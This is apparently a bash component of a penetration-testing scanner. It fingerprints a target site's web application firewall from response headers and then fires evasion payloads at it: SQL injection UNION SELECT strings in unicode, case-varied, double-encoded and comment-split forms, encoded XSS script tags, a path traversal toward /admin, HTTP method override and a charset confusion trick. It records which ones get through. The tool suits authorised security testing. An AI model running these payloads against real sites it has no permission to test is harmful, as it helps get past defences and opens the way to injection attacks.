#!/usr/bin/env bash
set -euo pipefail

usage() {
  echo "Usage: $0 <target> <output_dir>"
  echo "  target     - URL or domain to test for WAF and bypass techniques"
  echo "  output_dir - Directory for output files"
  echo ""
  echo "Exit codes:"
  echo "  0 - Success"
  echo "  1 - General error"
  echo "  3 - Rate limited"
  echo "  4 - Tool crash"
  echo "  5 - Fatal error"
  exit 1
}

[ $# -lt 2 ] && usage

TARGET="$1"
OUTPUT_DIR="$2"

mkdir -p "$OUTPUT_DIR"

for tool in curl jq; do
  if ! command -v "$tool" &>/dev/null; then
    echo "[ERROR] Required tool not found: $tool" >&2
    exit 5
  fi
done

if [[ "$TARGET" != http* ]]; then
  TARGET="https://$TARGET"
fi

TIMESTAMP=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
FINDINGS=()

detect_waf() {
  local url="$1"
  local waf_name=""
  local waf_details=()

  local headers
  headers=$(curl -sk -I -m 15 "$url" 2>/dev/null) || true

  # Cloudflare
  if echo "$headers" | grep -qi "cf-ray:"; then
    waf_details+=("Cloudflare (cf-ray header)")
    waf_name="Cloudflare"
  fi
  if echo "$headers" | grep -qi "server: cloudflare"; then
    waf_details+=("Cloudflare (Server header)")
    waf_name="Cloudflare"
  fi

  # AWS WAF
  if echo "$headers" | grep -qi "x-amzn-requestid:\|x-amz-cf-id:\|x-amz-apigw-id:"; then
    waf_details+=("AWS WAF/CloudFront")
    [ -z "$waf_name" ] && waf_name="AWS"
  fi

  # Akamai
  if echo "$headers" | grep -qi "X-Akamai-Transformed:\|x-check-cacheable:\|akamai-cache-status:"; then
    waf_details+=("Akamai")
    [ -z "$waf_name" ] && waf_name="Akamai"
  fi

  # ModSecurity
  if echo "$headers" | grep -qi "Mod-Security\|ModSecurity\|X-Mod-Sec"; then
    waf_details+=("ModSecurity")
    [ -z "$waf_name" ] && waf_name="ModSecurity"
  fi

  # Imperva / Incapsula
  if echo "$headers" | grep -qi "X-CDN: Incapsula\|X-Iinfo:\|visid_incap"; then
    waf_details+=("Imperva/Incapsula")
    [ -z "$waf_name" ] && waf_name="Imperva"
  fi

  # Sucuri
  if echo "$headers" | grep -qi "X-Sucuri-ID:\|x-sucuri-cache:"; then
    waf_details+=("Sucuri")
    [ -z "$waf_name" ] && waf_name="Sucuri"
  fi

  # Fastly
  if echo "$headers" | grep -qi "X-Served-By:.*cache\|Fastly-Debug-Digest:\|x-fastly-request-id:"; then
    waf_details+=("Fastly CDN")
    [ -z "$waf_name" ] && waf_name="Fastly"
  fi

  # Barracuda
  if echo "$headers" | grep -qi "barra_counter_session:"; then
    waf_details+=("Barracuda WAF")
    [ -z "$waf_name" ] && waf_name="Barracuda"
  fi

  # F5 BIG-IP ASM
  if echo "$headers" | grep -qi "TS[a-f0-9]{8}=\|X-WA-Info:\|F5-TrafficShield:"; then
    waf_details+=("F5 BIG-IP ASM")
    [ -z "$waf_name" ] && waf_name="F5"
  fi

  # Detect WAF by sending malicious payload and checking for block response
  local test_url="${url}?test=<script>alert(1)</script>&sql=1+OR+1=1--"
  local block_response
  block_response=$(curl -sk -m 15 -o /dev/null -w "%{http_code}" "$test_url" 2>/dev/null) || true

  if [ "$block_response" = "403" ] || [ "$block_response" = "406" ] || [ "$block_response" = "501" ]; then
    waf_details+=("WAF blocking detected (HTTP $block_response on malicious payload)")
    [ -z "$waf_name" ] && waf_name="Unknown WAF"
  fi

  local details_json
  details_json=$(printf '%s\n' "${waf_details[@]}" | jq -R . | jq -s . 2>/dev/null || echo '[]')
  echo "{\"waf_name\":\"$waf_name\",\"indicators\":$details_json,\"block_code\":\"$block_response\"}"
}

test_bypass() {
  local url="$1"
  local payload="$2"
  local bypass_technique="$3"
  local injection_method="$4"
  local test_url=""
  local extra_headers=()

  case "$injection_method" in
    "query")
      test_url="${url}?q=${payload}"
      ;;
    "path")
      test_url="${url}/${payload}"
      ;;
    "header_ct")
      test_url="$url"
      extra_headers+=("-H" "Content-Type: ${payload}")
      ;;
    *)
      test_url="${url}?bypass_test=${payload}"
      ;;
  esac

  local http_code
  http_code=$(curl -sk -m 15 -o /dev/null -w "%{http_code}" \
    "${extra_headers[@]}" \
    "$test_url" 2>/dev/null) || true

  local bypassed=false
  local detail=""

  if [ "$http_code" != "403" ] && [ "$http_code" != "406" ] && [ "$http_code" != "501" ] && [ "$http_code" != "000" ]; then
    bypassed=true
    detail="Payload delivered (HTTP $http_code) - WAF may not have blocked it"
  else
    detail="Blocked (HTTP $http_code)"
  fi

  local payload_safe
  payload_safe=$(echo "$payload" | sed 's/"/\\"/g')
  local technique_safe
  technique_safe=$(echo "$bypass_technique" | sed 's/"/\\"/g')
  local url_safe
  url_safe=$(echo "$test_url" | sed 's/"/\\"/g')
  local detail_safe
  detail_safe=$(echo "$detail" | sed 's/"/\\"/g')

  echo "{\"test_url\":\"$url_safe\",\"technique\":\"$technique_safe\",\"http_code\":\"$http_code\",\"bypassed\":$bypassed,\"severity\":\"medium\",\"detail\":\"$detail_safe\"}"
}

echo "[*] Starting WAF detection and bypass testing on $TARGET" >&2

# Detect WAF first
echo "[*] Detecting WAF..." >&2
WAF_INFO=$(detect_waf "$TARGET")
WAF_NAME=$(echo "$WAF_INFO" | jq -r '.waf_name')

echo "[*] WAF detected: ${WAF_NAME:-none}" >&2

BYPASS_RESULTS=()

# Base malicious payload (SQLi)
BASE_PAYLOAD="1 UNION SELECT 1,2,3--"

# 1. Unicode normalization bypass
BYPASS_RESULTS+=($(test_bypass "$TARGET" "1%ef%bc%95%ef%bc%95UNION%ef%bc%95%ef%bc%95SELECT%ef%bc%95%ef%bc%951%2C2%2C3--" "unicode_normalization" "query"))

# 2. Case variation
BYPASS_RESULTS+=($(test_bypass "$TARGET" "1+UniOn+SeLeCt+1,2,3--" "case_variation" "query"))

# 3. Double encoding
BYPASS_RESULTS+=($(test_bypass "$TARGET" "1%2520UNION%2520SELECT%25201%2C2%2C3--" "double_encoding" "query"))

# 4. Comment insertion (MySQL)
BYPASS_RESULTS+=($(test_bypass "$TARGET" "1/*!50000UNION*//*!50000SELECT*/1,2,3--" "comment_insertion_mysql" "query"))

# 5. Comment insertion (generic)
BYPASS_RESULTS+=($(test_bypass "$TARGET" "1+UN/**/ION+SE/**/LECT+1,2,3--" "comment_split" "query"))

# 6. HTTP method override
bypass_code=$(curl -sk -m 15 -o /dev/null -w "%{http_code}" \
  -X POST \
  -H "X-HTTP-Method-Override: GET" \
  -H "X-Method-Override: GET" \
  "${TARGET}?q=1+UNION+SELECT+1,2,3--" 2>/dev/null) || true
BYPASS_RESULTS+=("{\"test_url\":\"$TARGET\",\"technique\":\"method_override\",\"http_code\":\"$bypass_code\",\"bypassed\":$([ "$bypass_code" != "403" ] && echo true || echo false),\"severity\":\"medium\",\"detail\":\"HTTP method override test\"}")

# 7. Content-Type confusion
BYPASS_RESULTS+=($(test_bypass "$TARGET" "application/x-www-form-urlencoded; charset=ibm037" "content_type_charset" "header_ct"))

# 8. Path normalization
BYPASS_RESULTS+=($(test_bypass "$TARGET" "..%2F..%2Fadmin" "path_normalization" "path"))

# 9. URL encoding variants for XSS
BYPASS_RESULTS+=($(test_bypass "$TARGET" "%3Cscript%3Ealert(1)%3C/script%3E" "url_encoded_xss" "query"))

# 10. Double URL encode XSS
BYPASS_RESULTS+=($(test_bypass "$TARGET" "%253Cscript%253Ealert(1)%253C%252Fscript%253E" "double_encoded_xss" "query"))

# Check for rate limiting
rate_check=$(curl -sk -m 10 -o /dev/null -w "%{http_code}" "$TARGET" 2>/dev/null) || true
if [ "$rate_check" = "429" ] || [ "$rate_check" = "503" ]; then
  echo "[WARN] Rate limiting detected (HTTP $rate_check)" >&2
  exit 3
fi

BYPASS_JSON=$(printf '%s\n' "${BYPASS_RESULTS[@]}" | jq -s '.')
BYPASSED_COUNT=$(echo "$BYPASS_JSON" | jq '[.[] | select(.bypassed == true)] | length')

cat > "$OUTPUT_DIR/waf_results.json" <<EOF
{
  "scan_type": "waf_bypass",
  "target": "$TARGET",
  "timestamp": "$TIMESTAMP",
  "waf_detection": $WAF_INFO,
  "summary": {
    "waf_detected": $([ -n "$WAF_NAME" ] && echo true || echo false),
    "waf_name": "$WAF_NAME",
    "bypass_tests": ${#BYPASS_RESULTS[@]},
    "potential_bypasses": $BYPASSED_COUNT
  },
  "bypass_results": $BYPASS_JSON
}
EOF

echo "[*] WAF bypass check complete. Results: $OUTPUT_DIR/waf_results.json" >&2
echo "[*] WAF: ${WAF_NAME:-Not detected}. Potential bypasses: $BYPASSED_COUNT" >&2

exit 0
